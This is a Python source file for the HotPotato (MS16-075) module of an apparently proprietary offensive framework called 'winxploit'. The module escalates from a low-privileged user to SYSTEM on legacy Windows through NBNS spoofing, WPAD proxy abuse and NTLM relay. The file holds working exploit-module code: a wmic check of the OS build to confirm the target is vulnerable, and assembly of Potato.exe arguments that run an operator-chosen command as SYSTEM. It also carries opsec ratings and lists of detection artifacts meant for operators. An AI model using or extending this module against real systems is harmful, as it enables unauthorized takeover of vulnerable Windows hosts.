"""
winxploit.modules.escalation.potato.hot_potato - HotPotato (MS16-075)
======================================================================

Implements the HotPotato privilege escalation technique which combines
NBNS spoofing, WPAD proxy abuse, and NTLM relay to escalate from a
low-privileged user to SYSTEM on legacy Windows systems.

**Mechanism**: The exploit spoofs NBNS responses on the local network to
redirect WPAD proxy resolution to a controlled HTTP server, which then
triggers NTLM authentication and relays the captured credentials to a
local service for command execution as SYSTEM.

.. warning::

    This technique is **extremely loud** -- it generates significant
    network traffic (broadcast NBNS spoofing) and is readily detected
    by modern security products and network monitoring.

Affected OS: Windows 7, Windows 8/8.1, Windows 10 pre-1803.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class HotPotato(PotatoModuleBase):
    """HotPotato privilege escalation via NBNS spoofing + WPAD + NTLM relay.

    This is a legacy technique (MS16-075) that only works on older,
    unpatched Windows systems.  Due to its network-level NBNS spoofing,
    it is the noisiest variant in the Potato family and should only be
    used as a last resort on systems where quieter methods are unavailable.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/hot_potato"
    description = (
        "HotPotato (MS16-075) -- NBNS spoofing + WPAD abuse + NTLM relay "
        "for SYSTEM escalation on legacy Windows"
    )
    authors = ["@FoxgloveSec", "Hackchive Labs"]
    references = [
        "https://foxglovesecurity.com/2016/01/16/hot-potato/",
        "https://github.com/foxglovesec/Potato",
        "https://attack.mitre.org/techniques/T1134/001/",
        "MS16-075",
    ]
    mitre_attack = ["T1134.001", "T1557.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (Potato executable)",
        "NBNS broadcast spoofing traffic",
        "HTTP listener on configurable port",
        "WPAD proxy configuration change",
    ]
    reliability = Reliability.DEPRECATED
    affected_os = [
        "Windows 7",
        "Windows 8",
        "Windows 8.1",
        "Windows 10 (pre-1803)",
        "Windows Server 2008 R2",
        "Windows Server 2012",
        "Windows Server 2012 R2",
    ]

    variant_name = "hot_potato"
    variant_binary = "Potato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="NBNS_IP",
            description="IP address to spoof in NBNS responses",
            option_type=OptionType.ADDRESS,
            required=False,
            default="127.0.0.1",
        )
        self.register_option(
            name="WPAD_PORT",
            description="Port for the WPAD proxy listener",
            option_type=OptionType.PORT,
            required=False,
            default=80,
        )
        self.register_option(
            name="EXHAUST_UDP",
            description="Attempt to exhaust UDP source ports before spoofing",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Check for SeImpersonatePrivilege and verify OS is pre-1803."""
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        # Verify OS version is within range
        try:
            stdout, _, _ = await self._exec(
                session, "wmic os get BuildNumber /value"
            )
            if stdout:
                for line in stdout.splitlines():
                    if "BuildNumber=" in line:
                        build = int(line.split("=")[1].strip())
                        if build >= 17134:  # 1803
                            return CheckResult.not_vulnerable(
                                details=(
                                    f"OS build {build} is >= 1803; "
                                    f"HotPotato is not effective on this version"
                                ),
                            )
                        return CheckResult.likely_vulnerable(
                            confidence=0.70,
                            details=(
                                f"OS build {build} is within affected range.  "
                                f"HotPotato may be applicable."
                            ),
                        )
        except Exception:
            pass

        return base_check

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build HotPotato command-line arguments."""
        command = self.get_option("COMMAND")
        nbns_ip = self.get_option("NBNS_IP")
        wpad_port = self.get_option("WPAD_PORT")
        exhaust = self.get_option("EXHAUST_UDP")

        args = [
            f'-ip "{nbns_ip}"',
            f"-cmd \"{command}\"",
            f"-disable_exhaust {'false' if exhaust else 'true'}",
        ]

        if wpad_port and wpad_port != 80:
            args.append(f"-wpad_port {wpad_port}")

        return " ".join(args)
